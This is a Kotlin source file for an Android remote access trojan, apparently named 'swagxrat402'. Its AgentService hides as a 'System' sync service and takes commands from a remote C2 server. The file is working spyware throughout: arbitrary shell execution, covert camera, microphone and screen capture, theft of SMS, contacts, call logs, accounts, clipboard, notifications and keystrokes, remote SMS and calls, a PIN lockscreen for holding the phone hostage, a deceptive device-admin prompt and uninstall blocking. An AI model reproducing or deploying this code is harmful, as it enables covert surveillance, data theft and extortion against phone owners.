package com.swagxrat402

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.app.admin.DevicePolicyManager
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.VibrationEffect
import android.os.Vibrator
import android.os.VibratorManager
import android.speech.tts.TextToSpeech
import android.speech.tts.UtteranceProgressListener
import android.widget.Toast
import java.io.File
import java.net.NetworkInterface
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class AgentService : Service() {

    private var client: C2? = null
    private lateinit var cfg: Config

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        cfg = Config.load(this)
        val nm = getSystemService(NotificationManager::class.java)
        nm.createNotificationChannel(
            NotificationChannel(CH, "System", NotificationManager.IMPORTANCE_MIN)
                .apply { setShowBadge(false) }
        )
        val n = Notification.Builder(this, CH)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("System")
            .setContentText("Sinkronisasi latar")
            .setOngoing(true)
            .build()

        val types = mutableListOf(ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            types += ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        }
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            types += ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        }
        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
            types += ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
        }

        try {
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(ID, n, types.reduce { a, b -> a or b })
            } else {
                startForeground(ID, n)
            }
        } catch (_: Throwable) {
            try {
                startForeground(ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            } catch (_: Throwable) {
            }
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (client == null) {
            val c = C2(
                cfg.host, cfg.port,
                onText = { line -> Thread { safeHandle(line) }.start() },
                onFile = { name, data ->
                    val r = Files.write(File(filesDir, "inbox"), name, data)
                    client?.sendText("$r\n")
                }
            )
            client = c
            c.start()
        }
        return START_STICKY
    }

    private fun safeHandle(line: String) {
        try {
            handle(line)
        } catch (e: Exception) {
            client?.sendText("err: ${e.message}\n")
        }
    }

    private fun handle(line: String) {
        val c = client ?: return
        if (!line.startsWith("!")) {
            c.sendText(Shell.exec(line))
            return
        }
        val sp = line.indexOf(' ')
        val cmd = if (sp < 0) line.substring(1) else line.substring(1, sp)
        val arg = if (sp < 0) "" else line.substring(sp + 1)
        val ts = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(Date())

        when (cmd) {
            "info" -> c.sendText(info())
            "apps" -> c.sendText(apps())
            "uptime" -> c.sendText(uptime())
            "cam" -> {
                val b = Camera.capture(this, arg.toIntOrNull() ?: 0)
                if (b != null) c.sendFile("cam_$ts.jpg", b) else c.sendText("cam gagal\n")
            }
            "mic" -> {
                val b = Mic.record(arg.toIntOrNull() ?: 10)
                if (b.isNotEmpty()) c.sendFile("mic_$ts.wav", b) else c.sendText("mic gagal\n")
            }
            "sms" -> c.sendText(Data.sms(this))
            "smsin" -> c.sendText(Buffer.dump(this, "sms_in"))
            "sendsms" -> {
                val parts = arg.split('|', limit = 2)
                c.sendText(
                    if (parts.size == 2) Data.sendSms(this, parts[0], parts[1])
                    else "format: !sendsms nomor|teks\n"
                )
            }
            "contacts" -> c.sendText(Data.contacts(this))
            "calls" -> c.sendText(Data.calls(this))
            "accounts" -> c.sendText(Data.accounts(this))
            "call" -> call(arg, c)
            "loc" -> c.sendText(Data.location(this) + "\n")
            "ls" -> c.sendText(Files.list(arg.ifEmpty { filesDir.absolutePath }) + "\n")
            "get" -> {
                val b = Files.read(arg)
                if (b != null) c.sendFile(File(arg).name.ifEmpty { "file.bin" }, b)
                else c.sendText("get gagal: $arg\n")
            }
            "rm" -> c.sendText(Files.delete(arg) + "\n")
            "clip" -> c.sendText(clipboard() + "\n")
            "clipwatch" -> {
                val res = clipboard()
                c.sendText("clip_current:$res\n")
            }
            "filewatch" -> {
                val b = Files.watch(arg.ifEmpty { filesDir.absolutePath })
                c.sendText("$b\n")
            }
            "notifs" -> c.sendText(Buffer.dump(this, "notif"))
            "keylog" -> c.sendText(Buffer.dump(this, "key"))
            "screen" -> {
                val k = KeylogService.instance
                if (k == null) {
                    c.sendText("aksesibilitas belum aktif\n")
                } else {
                    k.shot { bytes ->
                        if (bytes != null) c.sendFile("screen_$ts.jpg", bytes)
                        else c.sendText("screen gagal\n")
                    }
                }
            }
            "toast" -> toast(arg)
            "tts" -> tts(arg)
            "vibe" -> vibe(arg.toLongOrNull() ?: 500L)
            "flash" -> flash(arg)
            "open" -> openUrl(arg, c)
            "wall" -> wallpaper(arg, c)
            "lock" -> lock(c)
            "lockscreen" -> lockScreen(arg, c)
            "unlockscreen" -> unlockScreen(c)
            "admin" -> adminPrompt(c)
            "restart" -> {
                try {
                    val dpm = getSystemService(DevicePolicyManager::class.java)
                    if (!dpm.isDeviceOwnerApp(packageName)) {
                        c.sendText("bukan device owner, restart tidak bisa dari sini\n")
                        return
                    }
                    dpm.reboot(null)
                    c.sendText("restart command issued\n")
                } catch (e: Exception) {
                    c.sendText("restart gagal: ${e.message}\n")
                }
            }
            "antiuninstall" -> {
                val want = arg.trim() != "0"
                Prefs.setBool(this, "anti_uninstall", want)
                c.sendText("anti_uninstall=${if (want) "on" else "off"}\n")
            }
            "install" -> {
                c.sendText("""
                    !owner block      — blokir uninstall (device owner harus aktif dulu)
                    !owner release  — lepas device owner
                    adb shell dpm set-device-owner com.swagxrat402/.Admin  — set DO sekali pakai
                    setelah DO: !owner block
                    Pending uninstall handler akan aktif setelah DO.
                """.trimIndent() + "\n")
            }
            "owner" -> owner(arg.trim(), c)
            "shell" -> c.sendText(Shell.exec(arg))
            "guard" -> {
                val want = arg.trim() != "off"
                Prefs.setBool(this, "pending_uninstall", want)
                c.sendText("guard_uninstall=${if (want) "on" else "off"}\n")
            }
            else -> c.sendText("unknown: $cmd\n")
        }
    }

    private fun info(): String = buildString {
        appendLine("host=${cfg.host}:${cfg.port}")
        appendLine("model=${Build.MANUFACTURER} ${Build.MODEL}")
        appendLine("android=${Build.VERSION.RELEASE} sdk=${Build.VERSION.SDK_INT}")
        appendLine("pkg=$packageName pid=${android.os.Process.myPid()}")
        appendLine("ip=${ip()}")
        appendLine("battery=${battery()}")
        appendLine("admin=${adminActive()}")
        appendLine("a11y=${KeylogService.instance != null}")
        appendLine("notif=${notifEnabled()}")
    }

    private fun apps(): String {
        return try {
            val list = packageManager.getInstalledPackages(0)
            list.joinToString("\n") { it.packageName }
        } catch (e: Exception) {
            "apps err: ${e.message}"
        }
    }

    private fun uptime(): String {
        val ms = android.os.SystemClock.elapsedRealtime()
        val rt = Runtime.getRuntime()
        val st = android.os.StatFs(filesDir.absolutePath)
        return buildString {
            appendLine("uptime=${ms / 1000}s")
            appendLine("mem_free=${(rt.freeMemory() / 1048576)}MB mem_total=${(rt.totalMemory() / 1048576)}MB")
            appendLine("disk_free=${(st.availableBytes / 1048576)}MB disk_total=${(st.totalBytes / 1048576)}MB")
        }
    }

    private fun ip(): String = try {
        NetworkInterface.getNetworkInterfaces().toList()
            .filter { it.isUp && !it.isLoopback }
            .flatMap { it.inetAddresses.toList() }
            .firstOrNull { !it.isLoopbackAddress && it.address.size == 4 }
            ?.hostAddress ?: "?"
    } catch (_: Exception) {
        "?"
    }

    private fun battery(): String {
        val i = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val lvl = i?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = i?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
        return "${lvl * 100 / scale}%"
    }

    private fun adminActive(): Boolean = try {
        getSystemService(DevicePolicyManager::class.java)
            .isAdminActive(ComponentName(this, Admin::class.java))
    } catch (_: Exception) {
        false
    }

    private fun notifEnabled(): Boolean = try {
        android.provider.Settings.Secure.getString(
            contentResolver, "enabled_notification_listeners"
        )?.contains(packageName) == true
    } catch (_: Exception) {
        false
    }

    private fun clipboard(): String = try {
        val cm = getSystemService(ClipboardManager::class.java)
        cm.primaryClip?.getItemAt(0)?.coerceToText(this)?.toString() ?: "(kosong)"
    } catch (_: Exception) {
        "(kosong)"
    }

    private fun toast(msg: String) {
        if (msg.isEmpty()) return
        Handler(Looper.getMainLooper()).post {
            Toast.makeText(this, msg, Toast.LENGTH_LONG).show()
        }
    }

    private fun tts(msg: String) {
        if (msg.isEmpty()) return
        Handler(Looper.getMainLooper()).post {
            var engine: TextToSpeech? = null
            engine = TextToSpeech(this) { status ->
                val t = engine
                if (status == TextToSpeech.SUCCESS && t != null) {
                    t.language = Locale.getDefault()
                    t.setOnUtteranceProgressListener(object : UtteranceProgressListener() {
                        override fun onStart(utteranceId: String?) {}
                        override fun onDone(utteranceId: String?) {
                            try {
                                t.shutdown()
                            } catch (_: Exception) {
                            }
                        }

                        @Deprecated("x")
                        override fun onError(utteranceId: String?) {
                            try {
                                t.shutdown()
                            } catch (_: Exception) {
                            }
                        }
                    })
                    t.speak(msg, TextToSpeech.QUEUE_FLUSH, null, "xr402")
                } else {
                    try {
                        t?.shutdown()
                    } catch (_: Exception) {
                    }
                }
            }
        }
    }

    private fun vibe(ms: Long) {
        try {
            val v: Vibrator = if (Build.VERSION.SDK_INT >= 31) {
                (getSystemService(VibratorManager::class.java)).defaultVibrator
            } else {
                getSystemService(VIBRATOR_SERVICE) as Vibrator
            }
            v.vibrate(VibrationEffect.createOneShot(ms.coerceIn(50L, 10000L), VibrationEffect.DEFAULT_AMPLITUDE))
        } catch (_: Exception) {
        }
    }

    private fun flash(arg: String) {
        try {
            val cm = getSystemService(CameraManager::class.java)
            val id = cm.cameraIdList.firstOrNull {
                cm.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return
            val on = arg != "off"
            cm.setTorchMode(id, on)
            if (on) {
                val sec = arg.toIntOrNull() ?: 10
                Handler(Looper.getMainLooper()).postDelayed({
                    try {
                        cm.setTorchMode(id, false)
                    } catch (_: Exception) {
                    }
                }, sec.coerceIn(1, 300) * 1000L)
            }
        } catch (_: Exception) {
        }
    }

    private fun openUrl(url: String, c: C2) {
        if (url.isEmpty()) {
            c.sendText("url kosong\n")
            return
        }
        try {
            startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(url)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            c.sendText("opened\n")
        } catch (e: Exception) {
            c.sendText("open gagal: ${e.message}\n")
        }
    }

    private fun wallpaper(url: String, c: C2) {
        if (url.isEmpty()) {
            c.sendText("url kosong\n")
            return
        }
        Thread {
            try {
                val wm = getSystemService(android.app.WallpaperManager::class.java)
                URL(url).openStream().use { input ->
                    wm.setStream(input)
                }
                c.sendText("wallpaper ok\n")
            } catch (e: Exception) {
                c.sendText("wallpaper gagal: ${e.message}\n")
            }
        }.start()
    }

    private fun call(number: String, c: C2) {
        if (number.isEmpty()) {
            c.sendText("nomor kosong\n")
            return
        }
        try {
            startActivity(
                Intent(Intent.ACTION_CALL, Uri.parse("tel:$number"))
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            )
            c.sendText("calling $number\n")
        } catch (e: Exception) {
            c.sendText("call gagal: ${e.message}\n")
        }
    }

    private fun lock(c: C2) {
        try {
            val dpm = getSystemService(DevicePolicyManager::class.java)
            if (!dpm.isAdminActive(ComponentName(this, Admin::class.java))) {
                c.sendText("admin belum aktif\n")
                return
            }
            dpm.lockNow()
            c.sendText("locked\n")
        } catch (e: Exception) {
            c.sendText("lock gagal: ${e.message}\n")
        }
    }

    // lockscreen <pin>|<pesan> — pin opsional bila sudah pernah diset; pesan opsional
    private fun lockScreen(arg: String, c: C2) {
        val parts = arg.split('|', limit = 2)
        val pin = parts.getOrNull(0)?.trim().orEmpty()
        val msg = parts.getOrNull(1)?.trim().orEmpty()
        if (pin.isNotEmpty()) {
            if (pin.length < 4) {
                c.sendText("pin minimal 4 digit\n")
                return
            }
            Prefs.setPin(this, pin)
        } else if (!Prefs.hasPin(this)) {
            c.sendText("format: !lockscreen <pin>|<pesan>\n")
            return
        }
        if (msg.isNotEmpty()) Prefs.setLockMsg(this, msg)
        Prefs.setLockAttempts(this, 0)
        try {
            startActivity(
                Intent(this, LockActivity::class.java)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            )
            c.sendText("lockscreen aktif\n")
        } catch (e: Exception) {
            c.sendText("lockscreen gagal: ${e.message}\n")
        }
    }

    private fun unlockScreen(c: C2) {
        Prefs.clearLock(this)
        val wasOpen = LockActivity.instance != null
        Handler(Looper.getMainLooper()).post { LockActivity.instance?.finish() }
        c.sendText(if (wasOpen) "lockscreen dibuka\n" else "lockscreen tidak aktif\n")
    }

    private fun adminPrompt(c: C2) {
        try {
            startActivity(
                Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, ComponentName(this, Admin::class.java))
                    .putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Aktifkan perlindungan sistem")
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            )
            c.sendText("prompt admin dibuka\n")
        } catch (e: Exception) {
            c.sendText("admin gagal: ${e.message}\n")
        }
    }

    private fun owner(arg: String, c: C2) {
        val dpm = getSystemService(DevicePolicyManager::class.java)
        if (!dpm.isDeviceOwnerApp(packageName)) {
            c.sendText("bukan device owner\n")
            return
        }
        when (arg) {
            "block" -> {
                dpm.setUninstallBlocked(ComponentName(this, Admin::class.java), packageName, true)
                c.sendText("uninstall diblokir\n")
            }
            "unblock" -> {
                dpm.setUninstallBlocked(ComponentName(this, Admin::class.java), packageName, false)
                c.sendText("uninstall dibuka\n")
            }
            "release" -> {
                dpm.clearDeviceOwnerApp(packageName)
                c.sendText("device owner dilepas\n")
            }
            else -> c.sendText("usage: !owner block|unblock|release\n")
        }
    }

    companion object {
        private const val CH = "sys"
        private const val ID = 1001
    }
}
